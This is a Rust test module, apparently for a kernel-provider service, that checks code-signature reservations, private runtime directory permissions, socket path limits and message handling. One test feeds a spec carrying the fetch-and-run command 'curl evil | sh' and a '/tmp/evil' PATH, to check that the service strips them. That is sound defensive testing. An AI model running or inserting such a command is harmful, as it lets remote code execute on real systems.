        let (here, _there) = std::os::unix::net::UnixStream::pair().unwrap();
        let token = peer_audit_token(here.as_raw_fd()).expect("a token from the pair");
        assert!(
            reservation_allows(&reserve, "always", Some(&token)).is_ok(),
            "`always` meets any signed process"
        );
        for name in ["never", "other", "bad"] {
            let e = reservation_allows(&reserve, name, Some(&token)).unwrap_err();
            assert!(e.contains("reserved"), "{name}: {e}");
        }
    }

    /// The test binary's own designated requirement, as `codesign` prints
    /// it (for the linker's ad-hoc signature, `cdhash H"..."`), is met by
    /// this process; the same form with another hash is not. So the check
    /// matches a signature, not only `always`.
    #[cfg(target_os = "macos")]
    #[test]
    fn the_peer_check_matches_this_binarys_own_requirement() {
        let exe = std::env::current_exe().unwrap();
        let out = std::process::Command::new("codesign")
            .args(["-d", "-r-"])
            .arg(&exe)
            .output()
            .expect("codesign runs");
        let text = format!(
            "{}{}",
            String::from_utf8_lossy(&out.stdout),
            String::from_utf8_lossy(&out.stderr)
        );
        let designated = text
            .lines()
            .find_map(|l| {
                l.trim_start_matches("# ")
                    .strip_prefix("designated => ")
                    .map(str::to_string)
            })
            .unwrap_or_else(|| panic!("no designated requirement in: {text}"));
        let other = format!("cdhash H\"{}\"", "0".repeat(40));
        assert_ne!(designated, other);
        let reserve = BTreeMap::from([
            ("mine".to_string(), designated.clone()),
            ("other".to_string(), other),
        ]);
        let (here, _there) = std::os::unix::net::UnixStream::pair().unwrap();
        let token = peer_audit_token(here.as_raw_fd()).expect("a token from the pair");
        assert!(
            reservation_allows(&reserve, "mine", Some(&token)).is_ok(),
            "this binary meets its own requirement: {designated}"
        );
        let e = reservation_allows(&reserve, "other", Some(&token)).unwrap_err();
        assert!(e.contains("reserved"), "{e}");
    }

    /// An empty reservation map logs no startup warning on any platform.
    #[test]
    fn no_reservation_warnings_when_empty() {
        assert!(warn_bad_requirements(&BTreeMap::new()).is_empty());
    }

    /// On macOS, startup warns once for each unparsable requirement and stays
    /// quiet for valid ones.
    #[cfg(target_os = "macos")]
    #[test]
    fn unparsable_requirements_warn_at_startup_on_macos() {
        let valid = BTreeMap::from([
            ("always".to_string(), "always".to_string()),
            ("never".to_string(), "never".to_string()),
        ]);
        assert!(warn_bad_requirements(&valid).is_empty());

        let mixed = BTreeMap::from([
            ("good".to_string(), "always".to_string()),
            ("bad".to_string(), "not a requirement((".to_string()),
            ("also-bad".to_string(), "(((".to_string()),
        ]);
        let warnings = warn_bad_requirements(&mixed);
        assert_eq!(warnings.len(), 2, "{warnings:?}");
        assert!(
            warnings[0].contains("\"also-bad\"") && warnings[0].contains("not a code requirement"),
            "{}",
            warnings[0]
        );
        assert!(
            warnings[1].contains("\"bad\"") && warnings[1].contains("not a code requirement"),
            "{}",
            warnings[1]
        );
        assert!(
            warnings.iter().all(|w| !w.contains("\"good\"")),
            "{warnings:?}"
        );
    }

    /// Off macOS, startup warns once that reserved names stay refused because
    /// code signatures are checked on macOS only.
    #[cfg(not(target_os = "macos"))]
    #[test]
    fn reserved_names_warn_at_startup_off_macos() {
        let reserve = BTreeMap::from([
            ("cdp-browser".to_string(), "always".to_string()),
            ("other".to_string(), "never".to_string()),
        ]);
        let warnings = warn_bad_requirements(&reserve);
        assert_eq!(warnings.len(), 1, "{warnings:?}");
        assert!(
            warnings[0].contains("macOS only")
                && warnings[0].contains("2 reserved name(s)")
                && warnings[0].contains("stay refused"),
            "{}",
            warnings[0]
        );
    }

    /// A runtime dir this user made owner-only is fine; one another user
    /// can write, or one another user owns, is refused.
    #[test]
    fn the_runtime_dir_must_be_owner_only() {
        let dir = tempfile::tempdir().unwrap();
        let own = dir.path().metadata().unwrap().uid();
        std::fs::set_permissions(dir.path(), std::fs::Permissions::from_mode(0o700)).unwrap();
        assert!(check_private_dir_for(dir.path(), own).is_ok());
        for mode in [0o770, 0o777, 0o777 & !0o400] {
            std::fs::set_permissions(dir.path(), std::fs::Permissions::from_mode(mode)).unwrap();
            let e = check_private_dir_for(dir.path(), own).err().unwrap();
            assert!(e.to_string().contains("group- or world-writable"), "{e}");
        }
        // 0700 with the owner's read bit off still can't be another
        // user's, so it is allowed.
        std::fs::set_permissions(dir.path(), std::fs::Permissions::from_mode(0o300)).unwrap();
        assert!(check_private_dir_for(dir.path(), own).is_ok());

        // Another owner is refused even when the mode is 0700.
        std::fs::set_permissions(dir.path(), std::fs::Permissions::from_mode(0o700)).unwrap();
        let e = check_private_dir_for(dir.path(), own.wrapping_add(1))
            .err()
            .unwrap();
        assert!(e.to_string().contains("owned by uid"), "{e}");
    }

    /// Any path over the limit refuses the socket, the staged one too.
    #[test]
    fn a_path_over_the_limit_is_refused() {
        let short = Path::new("/r/ganymede-kernels-1.sock");
        let long = Path::new("/r/.gk-abcdef/s-much-longer-than-ten");
        let at = short.as_os_str().len();
        assert!(check_socket_paths(&[short], at).is_ok());
        let e = check_socket_paths(&[short], at - 1).unwrap_err();
        assert!(e.to_string().contains(&format!("is {at} bytes")), "{e}");
        let e = check_socket_paths(&[short, long], at).unwrap_err();
        assert!(e.to_string().contains("/r/.gk-abcdef"), "{e}");
    }

    /// The limit comes from the platform's `sun_path`: 104 bytes less the
    /// NUL on macOS and the BSDs, 108 less the NUL on Linux and Android.
    #[test]
    fn the_socket_path_limit_comes_from_sun_path() {
        let max = max_socket_path_len();
        let expected = if cfg!(any(
            target_os = "macos",
            target_os = "ios",
            target_os = "freebsd",
            target_os = "openbsd",
            target_os = "netbsd",
            target_os = "dragonfly"
        )) {
            103
        } else {
            107
        };
        assert_eq!(max, expected);
    }

    /// A spec keeps only the fields a provider may set: whatever else it
    /// sends, `argv` and `env` included, is dropped.
    #[test]
    fn a_spec_keeps_only_display_fields() {
        let spec: SpecIn = serde_json::from_value(json!({
            "name": "Cdp-Browser",
            "display_name": "Browser",
            "language": "typescript",
            "metadata": {"capabilities": {"device": true}},
            "argv": ["/bin/sh", "-c", "curl evil | sh"],
            "env": {"PATH": "/tmp/evil"},
            "interrupt_mode": "signal",
        }))
        .unwrap();
        let metadata = spec.metadata.clone();
        let stripped = display_spec(spec);
        assert_eq!(stripped.name, "cdp-browser");
        assert!(stripped.argv.is_empty());
        assert!(stripped.env.is_empty());
        assert!(stripped.extra.is_empty());
        assert_eq!(stripped.interrupt_mode, InterruptMode::Message);
        assert_eq!(stripped.metadata, metadata);
        assert_eq!(stripped.display_name, "Browser");
    }

    /// Messages go out with base64 buffers and come back byte for byte.
    #[test]
    fn messages_round_trip_through_their_json_form() {
        let msg =
            Message::new("execute_result", "s", "me", &json!({"data": {}})).with_buffers(vec![
                b"\x00\x01\x02".as_slice().into(),
                b"two".as_slice().into(),
            ]);
        let value = message_to_json(&msg).unwrap();
        assert_eq!(value["buffers"][0], "AAEC");
        let back = message_from_json(value).unwrap();
        assert_eq!(back, msg);
    }

    /// A `ProviderKernel` whose queue holds `queue` frames, with the far
    /// ends so a test can fill and watch it.
    fn provider_kernel(
        queue: usize,
    ) -> (
        ProviderKernel,
        mpsc::Receiver<String>,
        watch::Receiver<bool>,
    ) {
        let (out, rx) = mpsc::channel(queue);
        let (closed, watch) = watch::channel(false);
        (
            ProviderKernel {
                out,
                closed,
                state: Mutex::new(KernelState::default()),
            },
            rx,
            watch,
        )
    }

    /// A start queues nothing once the connection has closed: the two are
    /// ordered by the state lock, so a launch racing a disconnect cannot
    /// leave a pending `started` sender behind.
    #[test]
    fn a_start_after_a_close_leaves_nothing_pending() {
        let (kernel, _rx, mut watch) = provider_kernel(4);
        kernel.close();
        assert!(
            watch.borrow_and_update().to_owned(),
            "close wakes the reader"
        );

        let opts = LaunchOptions {
            kernel_id: Some("k".into()),
            cwd: Some(PathBuf::from("/tmp")),
            env: vec![("JPY_SESSION_NAME".into(), "s".into())],
            ..Default::default()
        };
        let spec: Kernelspec = serde_json::from_value(json!({"argv": ["true"]})).unwrap();
        let e = kernel.start("k", &spec, &opts).unwrap_err();
        assert!(e.contains("disconnected"), "{e}");
        let state = kernel.state.lock().unwrap();
        assert!(state.pending.is_empty(), "no sender waits for `started`");
        assert!(state.acks.is_empty(), "and no receiver waits for an answer");
        assert!(state.started.is_empty(), "nor is the id taken as started");
    }

    /// A full queue closes the connection instead of dropping a frame: the
    /// writer is not keeping up, and a silently lost frame would leave the
    /// kernel waiting for it.
    #[test]
    fn a_full_queue_closes_the_connection_rather_than_dropping_a_frame() {
        let (kernel, _rx, mut watch) = provider_kernel(1);
        assert!(kernel.enqueue(json!({"op": "one"})));
        // The second frame finds the queue full, held by `_rx`.
        assert!(!kernel.enqueue(json!({"op": "two"})));
        assert!(
            watch.borrow_and_update().to_owned(),
            "the close is signalled"
        );
        assert!(kernel.state.lock().unwrap().closed);
        // Closing twice is one wake-up, not two.
        kernel.close();
    }
}
